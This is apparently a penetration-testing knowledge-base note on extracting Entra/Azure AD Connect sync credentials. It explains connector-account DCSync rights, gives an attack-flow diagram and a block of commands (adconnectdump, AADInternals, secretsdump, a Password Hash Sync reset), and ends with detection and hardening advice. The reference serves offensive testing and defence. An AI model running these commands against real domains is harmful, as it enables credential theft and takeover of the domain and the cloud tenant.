---
note_id: AD-7-01
title: "Entra Connect credential extraction"
type: technique
phase: hybrid
mitre: [T1552.001]
impact_tier: tier-0
state_modifying: false
tools: [aadinternals]
canvas_node_id: eb7a41d70cd4
tags: [active-directory, technique, phase/hybrid, mitre/T1552.001, tier-0]
---

# Entra Connect credential extraction

**MITRE:** `T1552.001`  |  **Phase:** `hybrid`  |  **Tools:** `aadinternals`
> **Detection:** Access to the ADSync/Entra Connect database.

---

### Affected object / attribute
**AAD Connect connector account** (`MSOL_*`) with **replication rights** on the domain, and the **on-prem sync credentials** stored encrypted in the AAD Connect SQL/LocalDB.

### Concept (deep)
Azure AD Connect needs to read and replicate directory data to synchronise it to Entra ID. The connector account is therefore effectively **DCSync-capable** by design. The host also stores the **on-premises sync account** and cloud credentials encrypted. Compromising the AAD Connect host yields both **domain replication** and a **cloud persistence path** (especially with Password Hash Sync, where resetting an on-prem password also resets the cloud password).

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[Host access to AAD Connect] --> B[Extract MSOL_/sync credentials]
    B --> C[DCSync with connector account]
    B --> D[Cloud Global Admin / PHS abuse]
    C --> E[Domain compromise]
    D --> E
```

### Exhaustive commands
```bash
# ── Remote extraction ─────────────────────────────────────────────────
python3 adconnectdump.py corp.local/admin:'Password123!'@10.10.10.5

# ── On-host extraction (PowerShell) ──────────────────────────────────
Import-Module AADInternals
Get-AADIntSyncCredentials
Get-AADIntGlobalAdmins

# ── DCSync with the connector account ────────────────────────────────
impacket-secretsdump -just-dc 'corp.local/MSOL_abc123$'@10.10.10.5

# ── Cloud pivot (PHS abuse) ───────────────────────────────────────────
# Reset an on-prem user's password → cloud password syncs
Set-ADAccountPassword -Identity victim -Reset
```

### Impact
- **Domain replication**: DCSync every hash.
- **Tenant takeover**: PHS abuse or connector credential misuse.

### Detection and defensive measures
- **4662** from the `MSOL_*` connector account outside its sync window.
- **Tier-0 the AAD Connect host**; restrict logon; use **gMSA** for the connector where supported.
- **Monitor** AAD Connect service account logons and configuration changes.

---

## Connections
- **Parent MOC:** [[07 - Cross-Forest, Hybrid & Cloud Pivot]]
- **Upstream / Prerequisites:** [[M6 - Domain Dominance]] *(MSOL_ acct)*
- **Downstream / Next Steps:** [[Entra ID PRT pivoting]] *(Entra sync)*, [[Pass-the-passkey]] *(hybrid auth)*
- **Tools Used:** [[AADInternals]]
- **Visual Map:** [[AD.canvas]]
